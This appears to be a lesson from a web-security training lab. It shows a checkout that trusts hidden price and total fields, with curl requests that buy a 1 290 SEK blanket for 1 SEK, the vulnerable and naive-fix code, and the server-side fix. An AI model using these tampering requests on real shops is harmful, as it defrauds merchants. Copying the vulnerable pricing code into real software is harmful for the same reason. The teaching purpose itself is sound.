---
id: client-trusted-price
category: A04
vulnerability: Price integrity
title: A checkout that charges the price the browser posts
target: shop
entry: login
modes: vulnerable, naive, fixed
order: 10
cwe: CWE-472
severity: 4
severity_reason: Any customer buys anything for one krona by editing the price the page posts
guide-1-field: customer
guide-2-field: secret
guide-2-submit: default
guide-6-field: customer
guide-7-field: secret
guide-7-submit: default
guide-12-field: customer
guide-13-field: secret
guide-13-submit: default
guide-1-why: Anna Berg is an ordinary customer of the shop. She signs in in her own browser.
guide-2-why: Her password. The shop opens her checkout: the wool blanket, 1 290 SEK, and a Place order button.
guide-3-why: The button posts hidden fields, and the price is one of them. Anna signs in from her terminal too, so she can post the form herself. The session goes into `~/vulnerable.jar`.
guide-4-why: The checkout's form with one change, `price=1`. The shop answers `303` and the address of her new order.
guide-5-why: Her Orders page: the wool blanket, charged 1 SEK. The shop charged her card the price her own request named.
guide-6-why: The team's fix after a pentest: the line's price comes from the catalogue now. Sign in again in this mode.
guide-7-why: The same password. Each mode has its own sessions.
guide-8-why: And the terminal's session for this mode, in `~/naive.jar`.
guide-9-why: The same `price=1` order: `400`, "Your basket changed." Naive now needs the total the page posts, and this request has none.
guide-10-why: The catalogue's price and `total=1`. The line is priced correctly, but the card is charged the total the browser computed: `303`.
guide-11-why: Orders: the wool blanket at 1 290 SEK on the order's line, and charged 1 SEK. The fix moved the trust from one hidden field to the next.
guide-12-why: Fixed prices the order on the server. Sign in once more.
guide-13-why: And the password.
guide-14-why: The terminal's session for this mode, in `~/fixed.jar`.
guide-15-why: The same edited total, `total=1`: `303`, an order like any other. The shop no longer reads the posted price or total at all.
guide-16-why: Orders: charged 1 290 SEK, the catalogue's price times the quantity. The page's own Place order works as before.
summary-vulnerability: The checkout charges `form.price * form.qty`: the price is a hidden field of the page, so it is whatever the request says.
summary-exploit: Anna posts the checkout form with `price=1` and her Orders page lists the wool blanket charged 1 SEK.
summary-fix: The server computes `item.price * form.qty` from the catalogue and never reads the posted price or total.
guide-5-highlight: 1 SEK
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html
source: shop/src/variants/client-trusted-price
---

## What

Nordvik's checkout shows the basket, its total and a **Place order** button. To keep the server simple, the page
carries the order in hidden form fields, and the button posts them:

```html
<input type="hidden" name="item" value="wool-blanket">
<input type="hidden" name="qty" value="1">
<input type="hidden" name="price" value="1290">
<input type="hidden" name="total" value="1290">
```

Hidden fields are hidden from the page, not from the person whose browser it is. The browser's developer tools edit
them, a proxy rewrites them, and `curl` posts any value with the customer's own session. If the shop charges the
price the request names, every customer sets their own prices. This is an **insecure design**: the system trusts a
value it handed to the client as if the client could not change it.

The attacker is Anna Berg, an ordinary customer. The Victim pane is her own browser, and her terminal posts the form.

## Demo

**1. Vulnerable.** Anna signs in:

```victim
anna.berg
```

```victim
midsommar-pole-7
```

The shop opens her checkout: **Wool blanket, fjord blue**, 1 290 SEK. She signs in from her terminal as well, so
her requests carry her own session:

```attacker-terminal
curl -s -o /dev/null -c ~/vulnerable.jar -d 'customer=anna.berg&secret=midsommar-pole-7' http://10.68.0.11:3000/v/client-trusted-price/vulnerable/login
```

and posts the checkout's form with one change, the price:

```attacker-terminal
curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' -b ~/vulnerable.jar -d 'item=wool-blanket&qty=1&price=1' http://10.68.0.11:3000/v/client-trusted-price/vulnerable/checkout
```

`303` and the address of her new order. Her orders:

```victim-link
orders
```

**Wool blanket, fjord blue × 1**, charged **1 SEK** to her card. The trace shows `posted qty=1, price=1, no total;
order #… charged 1 SEK`.

**2. Naive fix.** Switch to *Naive fix* (press `2`). After a pentest named the `price` field, the team prices each
line from the catalogue and charges the total the page posts. Sign in again:

```victim
anna.berg
```

```victim
midsommar-pole-7
```

```attacker-terminal
curl -s -o /dev/null -c ~/naive.jar -d 'customer=anna.berg&secret=midsommar-pole-7' http://10.68.0.11:3000/v/client-trusted-price/naive/login
```

The same order:

```attacker-terminal
curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' -b ~/naive.jar -d 'item=wool-blanket&qty=1&price=1' http://10.68.0.11:3000/v/client-trusted-price/naive/checkout
```

`400`: the checkout says "Your basket changed. Check it and try again." The request has no total. Anna sends the
catalogue's price, as the page does, and a total of her own:

```attacker-terminal
curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' -b ~/naive.jar -d 'item=wool-blanket&qty=1&price=1290&total=1' http://10.68.0.11:3000/v/client-trusted-price/naive/checkout
```

`303`.

```victim-link
orders
```

Charged **1 SEK** again. Open the order: the line says 1 290 SEK, the total 1 SEK. The fix checked the field the
report named and trusted the one next to it.

**3. Fixed.** Switch to *Fixed* (press `3`) and sign in:

```victim
anna.berg
```

```victim
midsommar-pole-7
```

```attacker-terminal
curl -s -o /dev/null -c ~/fixed.jar -d 'customer=anna.berg&secret=midsommar-pole-7' http://10.68.0.11:3000/v/client-trusted-price/fixed/login
```

The edited total:

```attacker-terminal
curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' -b ~/fixed.jar -d 'item=wool-blanket&qty=1&price=1290&total=1' http://10.68.0.11:3000/v/client-trusted-price/fixed/checkout
```

`303`, an ordinary order.

```victim-link
orders
```

Charged **1 290 SEK**: the catalogue's price times the quantity. The shop no longer reads the posted price or
total, so `price=1` gets the same answer. The page's own **Place order** works as before.

## Why

`vulnerable.ts` charges what the request says:

```ts
return { unitPrice: form.price, charged: form.price * form.qty };
```

- `form.price` is the hidden field's value, so it is whatever the customer sends. A hidden field, a `readonly`
  attribute or a disabled input stops nobody: the request is the customer's, not the page's.
- The shop has the real price in its own database. The page showed 1 290 SEK and the server never compared.

The naive fix prices the line from the catalogue, then charges the total:

```ts
return { unitPrice: item.price, charged: form.total };
```

- The total travels the same way as the price did, in a hidden field of the page, so it is just as much the
  customer's.
- The order now even looks right: its line says 1 290 SEK. Only the amount charged to the card is wrong, and that
  is the one number that matters.

## Fix

`fixed.ts` computes the charge on the server, from the catalogue's price and a quantity it has checked:

```ts
return { unitPrice: item.price, charged: item.price * form.qty };
```

- **The server prices the order.** The unit price comes from `products`, the total is the server's own
  multiplication, and the posted `price` and `total` are never read. The page still posts them; nothing reads them.
- **The client sends only what the customer chooses**: which item and how many. The checkout's plumbing checks that
  the item exists and the quantity is 1 to 10, the same in every mode.
- If a client must send an amount (a donation, a tip), check it against server-side rules: a minimum, a maximum,
  and the customer's right to choose it.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Anything in a request is the client's to change: hidden fields, prices, totals, discounts, `readonly` inputs and
  values a script computed.
- Fixing the one field a report named leaves the next one. Ask which values the client should decide at all.
- Price, total and anything else with money in it are computed on the server from its own data; the client says
  what and how many.
- Weakness: [CWE-472: External Control of Assumed-Immutable Web Parameter](https://cwe.mitre.org/data/definitions/472.html);
  the pattern is [CWE-602: Client-Side Enforcement of Server-Side Security](https://cwe.mitre.org/data/definitions/602.html).
- Further reading: the [OWASP Input Validation Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html).
